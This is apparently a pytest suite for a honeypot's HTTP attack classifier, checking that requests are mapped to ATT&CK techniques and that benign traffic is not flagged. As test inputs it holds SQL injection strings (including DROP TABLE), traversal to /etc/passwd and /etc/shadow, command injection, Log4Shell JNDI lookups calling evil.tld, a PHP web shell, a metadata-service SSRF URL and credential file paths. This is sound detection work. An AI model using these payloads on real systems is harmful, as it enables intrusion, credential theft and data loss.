"""Tests for HTTP attack classification."""

import pytest

from honeymind.intelligence.attack_mapper import TACTIC_ORDER
from honeymind.intelligence.web_attack_mapper import (
    ALL_TECHNIQUES,
    WEB_TECHNIQUES,
    WebAttackMapper,
    WebRequest,
    deep_unquote,
    try_base64,
)


@pytest.fixture
def mapper():
    return WebAttackMapper()


def req(path="/", query="", body="", ua="Mozilla/5.0", **headers):
    hdrs = {"User-Agent": ua}
    hdrs.update(headers)
    return WebRequest(
        method="GET",
        path=path,
        query=query,
        body=body,
        headers=hdrs,
        user_agent=ua,
        src_ip="203.0.113.9",
    )


class TestCatalogue:
    def test_web_techniques_have_valid_tactics(self):
        for t in WEB_TECHNIQUES.values():
            assert t.tactic in TACTIC_ORDER, f"{t.id}: {t.tactic}"

    def test_catalogue_merges_shell_and_web(self):
        assert "T1190" in ALL_TECHNIQUES  # web
        assert "T1033" in ALL_TECHNIQUES  # shell


class TestDecoding:
    def test_single_url_decode(self):
        assert deep_unquote("%27%20OR%201") == "' OR 1"

    def test_double_url_decode(self):
        assert deep_unquote("%2527%2520OR") == "' OR"

    def test_plain_text_unchanged(self):
        assert deep_unquote("/index.html") == "/index.html"

    def test_base64_payload_recovered(self):
        import base64

        blob = base64.b64encode(b"cat /etc/passwd; whoami").decode()
        assert "etc/passwd" in try_base64(f"cmd={blob}")

    def test_base64_ignores_short_strings(self):
        assert try_base64("id=42") == ""


class TestSQLInjection:
    @pytest.mark.parametrize(
        "payload",
        [
            "id=1' OR '1'='1",
            "id=1' or 1=1--",
            "id=1%27%20OR%20%271%27%3D%271",
            "id=admin'--",
            "id=1' UNION SELECT username,password FROM users--",
            "id=1' AND SLEEP(5)--",
            "id=1'; DROP TABLE users--",
            "id=1' AND @@version--",
            "id=-1 UNION SELECT 1,table_name FROM information_schema.tables",
        ],
    )
    def test_sqli_detected(self, mapper, payload):
        v = mapper.analyse(req("/api/v1/reports", payload))
        assert "T1190" in v.technique_ids, payload

    @pytest.mark.parametrize(
        "payload",
        [
            "id=42",
            "q=laptop",
            "page=2",
            "sort=price&order=asc",
            "name=O'Brien",
            "search=don't",
            "id=1",
        ],
    )
    def test_benign_query_not_flagged(self, mapper, payload):
        """False positives on ordinary traffic make the tool unusable."""
        v = mapper.analyse(req("/products", payload))
        assert not v.is_attack, payload


class TestTraversalAndInclusion:
    @pytest.mark.parametrize(
        "payload,tid",
        [
            ("file=../../../../etc/passwd", "T1083"),
            ("file=..%2f..%2f..%2fetc%2fshadow", "T1083"),
            ("file=%252e%252e%252f%252e%252e%252f", "T1083"),
            ("page=php://filter/resource=config", "T1190"),
            ("file=/proc/self/environ", "T1083"),
        ],
    )
    def test_traversal_detected(self, mapper, payload, tid):
        v = mapper.analyse(req("/download", payload))
        assert tid in v.technique_ids, payload

    def test_cloud_metadata_ssrf(self, mapper):
        v = mapper.analyse(req("/fetch", "url=http://169.254.169.254/latest/"))
        assert "T1592" in v.technique_ids


class TestCommandInjection:
    @pytest.mark.parametrize(
        "payload",
        [
            "host=127.0.0.1;id",
            "host=127.0.0.1|whoami",
            "host=127.0.0.1$(cat /etc/passwd)",
            "host=127.0.0.1&&id",
        ],
    )
    def test_command_injection_detected(self, mapper, payload):
        v = mapper.analyse(req("/ping", payload))
        assert "T1059.004" in v.technique_ids, payload


class TestHeaderChannels:
    """Attacks arrive in headers, not just URLs -- Log4Shell proved it."""

    def test_log4shell_in_user_agent(self, mapper):
        v = mapper.analyse(req("/", ua="${jndi:ldap://evil.tld/a}"))
        assert "T1190" in v.technique_ids
        assert any("Log4Shell" in c for c in v.attack_classes)

    def test_log4shell_in_x_forwarded_for(self, mapper):
        r = req("/")
        r.headers["X-Forwarded-For"] = "${jndi:rmi://evil.tld/x}"
        v = mapper.analyse(r)
        assert "T1190" in v.technique_ids

    def test_sqli_in_cookie(self, mapper):
        r = req("/")
        r.headers["Cookie"] = "sess=1' OR '1'='1"
        assert "T1190" in mapper.analyse(r).technique_ids


class TestWebShell:
    def test_php_upload_detected(self, mapper):
        v = mapper.analyse(req("/upload.php", body='filename="shell.php"'))
        assert "T1505.003" in v.technique_ids

    def test_php_source_with_system_detected(self, mapper):
        v = mapper.analyse(req("/upload.php", body='<?php system($_GET["cmd"]); ?>'))
        assert "T1505.003" in v.technique_ids

    def test_benign_upload_not_flagged(self, mapper):
        v = mapper.analyse(req("/upload.php", body='filename="report.pdf"'))
        assert "T1505.003" not in v.technique_ids


class TestSensitiveFiles:
    @pytest.mark.parametrize(
        "path",
        [
            "/.env",
            "/.git/config",
            "/config.php",
            "/wp-config.php",
            "/.aws/credentials",
            "/.htpasswd",
        ],
    )
    def test_secret_paths_flagged(self, mapper, path):
        assert "T1552.001" in mapper.analyse(req(path)).technique_ids

    @pytest.mark.parametrize(
        "path",
        [
            "/backup.sql",
            "/dump.sql",
            "/.svn/entries",
            "/.DS_Store",
        ],
    )
    def test_repository_exposure_flagged(self, mapper, path):
        assert "T1213" in mapper.analyse(req(path)).technique_ids


class TestScannerDetection:
    @pytest.mark.parametrize(
        "ua,name",
        [
            ("sqlmap/1.7.11#stable", "sqlmap"),
            ("gobuster/3.6", "gobuster"),
            ("Mozilla/5.0 (Nikto/2.5)", "Nikto"),
            ("Nuclei - Open-source", "Nuclei"),
            ("WPScan v3.8", "WPScan"),
            ("curl/8.0.1", "curl"),
            ("python-requests/2.31.0", "python-requests"),
            ("hydra/9.4", "Hydra"),
        ],
    )
    def test_scanner_identified(self, mapper, ua, name):
        assert mapper.detect_scanner(ua) == name

    def test_browser_not_flagged_as_scanner(self, mapper):
        ua = (
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/120.0 Safari/537.36"
        )
        assert mapper.detect_scanner(ua) == ""

    def test_scanner_alone_counts_as_scanning(self, mapper):
        """A recognised tool is vulnerability scanning even with no payload."""
        v = mapper.analyse(req("/", ua="Nuclei - Open-source"))
        assert v.is_attack and "T1595.002" in v.technique_ids

    def test_wordlist_scan_needs_a_burst(self, mapper):
        assert not mapper.detect_wordlist_scan(["/admin", "/login"])
        assert mapper.detect_wordlist_scan([f"/p{i}" for i in range(20)])


class TestCleanTraffic:
    @pytest.mark.parametrize(
        "path",
        [
            "/",
            "/index.html",
            "/docs",
            "/login",
            "/api/v1/status",
            "/robots.txt",
        ],
    )
    def test_normal_browsing_is_clean(self, mapper, path):
        v = mapper.analyse(req(path))
        assert not v.is_attack, path
